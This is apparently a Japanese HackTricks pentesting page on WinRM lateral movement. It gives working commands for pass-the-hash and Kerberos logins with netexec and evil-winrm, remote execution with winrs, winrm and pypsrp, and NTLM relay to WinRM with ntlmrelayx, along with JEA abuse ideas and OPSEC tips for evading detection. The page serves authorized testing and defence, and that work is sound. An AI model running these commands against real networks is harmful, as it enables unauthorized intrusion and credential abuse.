# WinRM

{{#include ../../banners/hacktricks-training.md}}

WinRMは、SMBサービス作成のトリックを使わずに**WS-Man/HTTP(S)** 経由でリモートシェルを利用できるため、Windows環境における最も便利な**ラテラルムーブメント**用トランスポートの1つです。ターゲットが**5985/5986**を公開しており、アカウントにリモート接続の権限があれば、「有効な認証情報」から「対話型シェル」へ非常にすばやく移行できることがあります。

**プロトコル／サービスの列挙**、リスナー、WinRMの有効化、`Invoke-Command`、一般的なクライアントの使い方については、こちらを確認してください：

{{#ref}}
../../network-services-pentesting/5985-5986-pentesting-winrm.md
{{#endref}}

## <span class="translation-source-anchor" id="why-operators-like-winrm"></span>オペレーターがWinRMを好む理由

- SMB/RPCではなく**HTTP/HTTPS**を使用するため、PsExec形式の実行がブロックされる環境でも機能することがよくあります。
- **Kerberos**を使用すれば、再利用可能な認証情報をターゲットに送信せずに済みます。
- **Windows**、**Linux**、**Python**のツール（`winrs`、`evil-winrm`、`pypsrp`、`netexec`）から問題なく利用できます。
- 対話型PowerShellリモート接続では、認証されたユーザーのコンテキストでターゲット上に **`wsmprovhost.exe`** が起動します。これは、サービスベースの実行とは運用上異なります。

## <span class="translation-source-anchor" id="access-model-and-prerequisites"></span>アクセスモデルと前提条件

実際には、WinRMによるラテラルムーブメントの成功は**3つ**の要素に左右されます：

1. ターゲットに**WinRMリスナー**（`5985`/`5986`）があり、アクセスを許可するファイアウォールルールが設定されていること。
2. アカウントがエンドポイントに**認証**できること。
3. アカウントに**リモート接続セッションを開く**権限があること。

このアクセスを得る一般的な方法：

- ターゲットの**ローカル管理者**であること。
- 新しいシステムでは**Remote Management Users**、またはこのグループを引き続き有効として扱うシステム／コンポーネントでは**WinRMRemoteWMIUsers__** のメンバーであること。
- ローカルセキュリティ記述子やPowerShellリモート接続のACL変更を通じて、明示的にリモート接続権限を委任されていること。

すでに管理者権限でマシンを制御している場合は、ここで説明する手法を使って、管理者グループに完全に所属させることなく**WinRMアクセスを委任する**こともできる点を覚えておいてください：

{{#ref}}
../active-directory-methodology/security-descriptors.md
{{#endref}}

### <span class="translation-source-anchor" id="authentication-gotchas-that-matter-during-lateral-movement"></span>ラテラルムーブメント時に重要となる認証上の注意点

- **Kerberosにはホスト名／FQDNが必要**です。IPアドレスで接続すると、通常、クライアントは**NTLM/Negotiate**にフォールバックします。
- **ワークグループ**環境や信頼関係をまたぐ特殊なケースでは、NTLMを使うには一般に**HTTPS**を使用するか、クライアント側でターゲットを**TrustedHosts**に追加する必要があります。
- ワークグループでNegotiate経由の**ローカルアカウント**を使う場合、組み込みのAdministratorアカウントを使うか、`LocalAccountTokenFilterPolicy=1`を設定しないと、UACのリモート制限によってアクセスできないことがあります。
- PowerShellのリモート接続では、既定で **`HTTP/<host>` SPN**が使用されます。`HTTP/<host>`が別のサービスアカウントにすでに登録されている環境では、WinRMのKerberos認証が`0x80090322`で失敗することがあります。ポートを含むSPNを使うか、そのSPNが存在する場合は **`WSMAN/<host>`** に切り替えてください。<sup>[[3]](#references)</sup>

パスワードスプレーで有効な認証情報を入手できた場合、WinRMで検証するのが、それらの認証情報でシェルを取得できるか確認する最速の方法であることがよくあります。

{{#ref}}
../active-directory-methodology/password-spraying.md
{{#endref}}

## <span class="translation-source-anchor" id="linux-to-windows-lateral-movement"></span>LinuxからWindowsへのラテラルムーブメント

### <span class="translation-source-anchor" id="netexec--crackmapexec-for-validation-and-one-shot-execution"></span>検証とワンショット実行にはNetExec / CrackMapExec

```bash
# Validate creds and execute a simple command
netexec winrm <HOST_FQDN> -u <USER> -p '<PASSWORD>' -x "whoami /all"

# Pass-the-Hash
netexec winrm <HOST_FQDN> -u <USER> -H <NTHASH> -x "hostname"

# PowerShell command instead of cmd.exe
netexec winrm <HOST_FQDN> -u <USER> -H <NTHASH> -X '$PSVersionTable'
```

### <span class="translation-source-anchor" id="evil-winrm-for-interactive-shells"></span>対話型シェルにはEvil-WinRM

`evil-winrm`は、**パスワード**、**NTハッシュ**、**Kerberosチケット**、**クライアント証明書**、ファイル転送、メモリ内でのPowerShell/.NET読み込みに対応しているため、Linuxから使える対話型オプションとして今も最も便利です。

```bash
# Password
evil-winrm -i <HOST_FQDN> -u <USER> -p '<PASSWORD>'

# Pass-the-Hash
evil-winrm -i <HOST_FQDN> -u <USER> -H <NTHASH>

# Kerberos using an existing ccache/kirbi
export KRB5CCNAME=./user.ccache
evil-winrm -i <HOST_FQDN> -r <REALM.LOCAL>
```

### <span class="translation-source-anchor" id="kerberos-spn-edge-case-http-vs-wsman"></span>Kerberos SPNの例外ケース：`HTTP`と`WSMAN`

デフォルトの **`HTTP/<host>`** SPNが原因でKerberos認証に失敗する場合は、代わりに **`WSMAN/<host>`** チケットを要求／使用してみてください。これは、`HTTP/<host>`がすでに別のサービスアカウントに関連付けられている、セキュリティ強化済み、または特殊なエンタープライズ環境で見られます。<sup>[[3]](#references)</sup>

```bash
# Example: use a WSMAN ticket instead of the default HTTP SPN
export KRB5CCNAME=administrator@WSMAN_srv01.domain.local@DOMAIN.LOCAL.ccache
evil-winrm -i srv01.domain.local -r DOMAIN.LOCAL --spn WSMAN
```

これは、汎用の`HTTP`チケットではなく、特に**WSMAN**サービスチケットを偽造または要求した場合の**RBCD / S4U**悪用後にも役立ちます。

### <span class="translation-source-anchor" id="certificate-based-authentication"></span>証明書ベースの認証

WinRMは**クライアント証明書認証**にも対応していますが、証明書はターゲット上の**ローカルアカウント**にマッピングされている必要があります。攻撃者の視点からは、次のような場合に重要です。

- WinRM用にマッピング済みの有効なクライアント証明書と秘密鍵をすでに窃取／エクスポートしている。
- **AD CS / Pass-the-Certificate**を悪用してプリンシパル用の証明書を取得し、別の認証経路へピボットした。
- パスワードベースのリモート操作を意図的に避けている環境で活動している。

```bash
evil-winrm -i <HOST_FQDN> -S -c user.crt -k user.key
```

クライアント証明書によるWinRMは、パスワード／ハッシュ／Kerberos認証ほど一般的ではありませんが、利用できる場合は、パスワードを変更しても有効な**パスワードレスのラテラルムーブメント**経路になります。

### <span class="translation-source-anchor" id="python--automation-with-pypsrp"></span>`pypsrp`を使ったPython／自動化

オペレーター用シェルではなく自動化が必要な場合、`pypsrp`を使えば、**NTLM**、**証明書認証**、**Kerberos**、**CredSSP**に対応したWinRM/PSRPをPythonから利用できます。<sup>[[2]](#references)</sup>

```python
from pypsrp.client import Client

client = Client(
    "srv01.domain.local",
    username="DOMAIN\\user",
    password="Password123!",
    ssl=False,
)
stdout, stderr, rc = client.execute_cmd("whoami /all")
print(stdout, stderr, rc)
```


高レベルの`Client`ラッパーより細かな制御が必要な場合、低レベルの`WSMan` + `RunspacePool` APIは、よくある次の2つのオペレーターの課題に役立ちます。

- 多くのPowerShellクライアントが想定するデフォルトの`HTTP`ではなく、Kerberosサービス／SPNとして **`WSMAN`** を強制する。
- `Microsoft.PowerShell`ではなく、**JEA**やカスタムセッション構成などの**デフォルト以外のPSRPエンドポイント**に接続する。

```python
from pypsrp.wsman import WSMan
from pypsrp.powershell import PowerShell, RunspacePool

wsman = WSMan(
    "srv01.domain.local",
    auth="kerberos",
    ssl=False,
    negotiate_service="WSMAN",
)

with wsman, RunspacePool(wsman, configuration_name="MyJEAEndpoint") as pool, PowerShell(pool) as ps:
    ps.add_script("whoami; Get-Command")
    output = ps.invoke()
    print(output)
```

### <span class="translation-source-anchor" id="custom-psrp-endpoints-and-jea-matter-during-lateral-movement"></span>カスタムPSRPエンドポイントとJEAがラテラルムーブメントで重要な理由

WinRM認証に成功しても、常に制限のないデフォルトの`Microsoft.PowerShell`エンドポイントに接続できるとは**限りません**。成熟した環境では、独自のACLや実行アカウントの動作を持つ**カスタムセッション構成**や**JEA**エンドポイントが公開されている場合があります。<sup>[[1]](#references)</sup>

すでにWindowsホストでコード実行できており、利用可能なリモート操作のインターフェースを把握したい場合は、登録済みのエンドポイントを列挙します。

```powershell
Get-PSSessionConfiguration | Select-Object Name, Permission
```

有用なエンドポイントが見つかった場合は、デフォルトのシェルではなく、そのエンドポイントを明示的に指定します。

```powershell
Enter-PSSession -ComputerName srv01.domain.local -ConfigurationName MyJEAEndpoint
```

実践上の攻撃への影響：

- **制限された**エンドポイントでも、サービス制御、ファイルアクセス、プロセス作成、または任意の .NET／外部コマンド実行に必要なコマンドレット／関数だけが公開されていれば、横展開には十分な場合があります。
- **設定に不備のある JEA**ロールは、`Start-Process`、広範なワイルドカード、書き込み可能なプロバイダー、または意図された制限からの脱出を可能にするカスタムプロキシ関数など、危険なコマンドを公開している場合に特に価値があります。
- **RunAs 仮想アカウント**または**gMSA**を基盤とするエンドポイントでは、実行するコマンドの実効セキュリティコンテキストが変わります。特に、gMSA を基盤とするエンドポイントでは、通常の WinRM セッションで従来の委任問題が発生する場合でも、**2 ホップ目でネットワーク上の ID を使用**できます。

カスタムの制限付きエンドポイントでは、実効的なコマンド権限とスクリプト権限を別々に確認してください。`Get-Command`の一覧が短いだけでは、既存の`.ps1`を実行できない証拠にはなりません。[JEA ロール機能](https://learn.microsoft.com/en-us/powershell/scripting/security/remoting/jea/role-capabilities)では、呼び出し可能なスクリプトパスが明示的に制御されます。他のカスタムエンドポイントでは、異なるセッション規則が適用される場合があります。許可されたスクリプトが、別のホスト用の資格情報を作成するために保存済みの`SecureString`を使う場合、明示的なキーを使わずに作成された blob には[Windows DPAPI](https://learn.microsoft.com/en-us/powershell/module/microsoft.powershell.security/convertfrom-securestring)が使われ、通常は復号に保護時のユーザーとマシンのコンテキストが必要です。書き込み可能なソースやコピーした blob をホスト間の権限昇格経路と見なす前に、スクリプトの ACL、許可された呼び出し方法、RunAs ID、および後続の資格情報に対する権限を確認してください。受動的な列挙中に、保護された値を出力しないでください。

ファイルパスを受け取る JEA カスタム関数については、登録済みエンドポイントの ACL、割り当てられたロール機能、および実効的な RunAs ID を併せて確認してください。呼び出し元が`NoLanguage`であっても、関数本体はシステムの既定の言語モードで実行される場合があります。また、仮想アカウントにローカル管理者権限が付与されていることもあります。関数が許可ディレクトリを単純な文字列のプレフィックスでチェックし、その後に渡されたパスを読み取る場合、`..`の要素によって、そのディレクトリの外を指すことがあります。境界を決めるのは、呼び出し元の言語モードや見かけ上のプレフィックスではなく、関数の ID で解決されたパスです。読み取り可能な`.psrc`または`.pssc`ファイルを、特権ファイル読み取りの問題と見なす前に、到達可能な関数と最終パスの検証を確認してください。Microsoft の[JEA ロール機能](https://learn.microsoft.com/en-us/powershell/scripting/security/remoting/jea/role-capabilities)と[セキュリティに関する考慮事項](https://learn.microsoft.com/en-us/powershell/scripting/security/remoting/jea/security-considerations)のガイダンスを参照してください。

## <span class="translation-source-anchor" id="windows-native-winrm-lateral-movement"></span>Windows ネイティブの WinRM 横展開

### `winrs.exe`

`winrs.exe`は組み込みのツールであり、対話型の PowerShell リモート処理セッションを開かずに**ネイティブの WinRM コマンド実行**を行いたい場合に便利です。

```cmd
winrs -r:srv01.domain.local cmd /c whoami
winrs -r:https://srv01.domain.local:5986 -u:DOMAIN\\user -p:Password123! hostname
```

忘れやすく、実際の運用で重要なフラグが 2 つあります。

- リモートプリンシパルがローカル管理者で**ない**場合、`/noprofile`が必要になることがよくあります。
- `/allowdelegate`を指定すると、リモートシェルが資格情報を**第 3 のホスト**に対して使用できるようになります（たとえば、コマンドで`\\fileserver\share`が必要な場合）。

```cmd
winrs -r:srv01.domain.local /noprofile cmd /c set
winrs -r:srv01.domain.local /allowdelegate cmd /c dir \\fileserver.domain.local\share
```

運用上、`winrs.exe`を使うと、一般に次のようなリモートプロセスチェーンが生成されます。

```text
svchost.exe (DcomLaunch) -> winrshost.exe -> cmd.exe /c <command>
```

サービスベースの exec や対話型 PSRP セッションとは異なるため、この点を覚えておく価値があります。

### <span class="translation-source-anchor" id="winrmcmd--ws-man-com-instead-of-powershell-remoting"></span>PowerShell リモート処理の代わりに`winrm.cmd`／WS-Man COM を使う

`Enter-PSSession`を使わずに、WS-Man 経由で WMI クラスを呼び出して**WinRM トランスポート**上で実行することもできます。トランスポートには WinRM を使いつつ、リモート実行のプリミティブは**WMI の`Win32_Process.Create`** になります。

```cmd
winrm invoke Create wmicimv2/Win32_Process @{CommandLine="cmd.exe /c whoami > C:\\Windows\\Temp\\who.txt"} -r:srv01.domain.local
```

このアプローチが有効なのは、次のような場合です。

- PowerShell のログが厳重に監視されている。
- **WinRM トランスポート**は使いたいが、従来の PS リモーティングのワークフローは使いたくない。
- **`WSMan.Automation`** COM オブジェクトを使ったカスタムツールを開発または使用している。

## <span class="translation-source-anchor" id="ntlm-relay-to-winrm-ws-man"></span>WinRM（WS-Man）への NTLM リレー

SMB リレーが署名によってブロックされ、LDAP リレーにも制約がある場合、**WS-Man/WinRM**は依然として魅力的なリレー先となる可能性があります。最近の `ntlmrelayx.py` には**WinRM リレーサーバー**が含まれており、**`wsman://`** または **`winrms://`** のターゲットにリレーできます。

```bash
# Relay to HTTP WinRM
ntlmrelayx.py -t wsman://srv01.domain.local --no-smb-server -smb2support

# Relay to HTTPS WinRM
ntlmrelayx.py -t winrms://srv01.domain.local --no-smb-server -smb2support
```

実用上の注意点は2つあります。

- リレーが最も有効なのは、ターゲットが **NTLM** を受け入れ、リレーされたプリンシパルに WinRM の使用が許可されている場合です。
- 最近の Impacket コードは、**`WSMANIDENTIFY: unauthenticated`** リクエストを明示的に処理するため、`Test-WSMan` のようなプローブによってリレーのフローが中断されることはありません。

最初の WinRM セッションを確立した後のマルチホップの制約については、次を確認してください。

{{#ref}}
../active-directory-methodology/kerberos-double-hop-problem.md
{{#endref}}

## <span class="translation-source-anchor" id="opsec-and-detection-notes"></span>OPSEC と検出に関する注意点

- **対話型 PowerShell リモーティング**では、通常、ターゲット上に **`wsmprovhost.exe`** が作成されます。
- **`winrs.exe`** は一般に **`winrshost.exe`** を作成し、その後、要求された子プロセスを作成します。
- カスタム **JEA** エンドポイントは、アクションを **`WinRM_VA_*`** 仮想アカウントまたは構成済みの **gMSA** として実行する場合があり、通常のユーザーコンテキストのシェルとはテレメトリとセカンドホップの動作が異なります。<sup>[[1]](#references)</sup>
- `cmd.exe` を直接使うのではなく PSRP を使う場合は、**ネットワークログオン**のテレメトリ、WinRM サービスイベント、PowerShell の運用ログおよびスクリプトブロックログが記録されることを想定してください。
- 単一のコマンドだけが必要なら、`winrs.exe` または単発の WinRM 実行のほうが、長時間継続する対話型リモーティングセッションより目立たない場合があります。
- Kerberos が利用できる場合は、信頼関係の問題と、クライアント側での煩雑な `TrustedHosts` の変更の両方を減らすため、IP + NTLM よりも **FQDN + Kerberos** を優先してください。

## <span class="translation-source-anchor" id="references"></span>参考資料

- [1] [Microsoft: JEA のセキュリティに関する考慮事項](https://learn.microsoft.com/en-us/powershell/scripting/security/remoting/jea/security-considerations?view=powershell-7.6)
- [2] [pypsrp README](https://github.com/jborean93/pypsrp)
- [3] [Microsoft: WinRM 経由で PowerShell をリモートサーバーに接続するときのエラー `0x80090322`](https://learn.microsoft.com/en-us/troubleshoot/windows-server/system-management-components/error-0x80090322-when-connecting-powershell-to-remote-server-via-winrm)


{{#include ../../banners/hacktricks-training.md}}
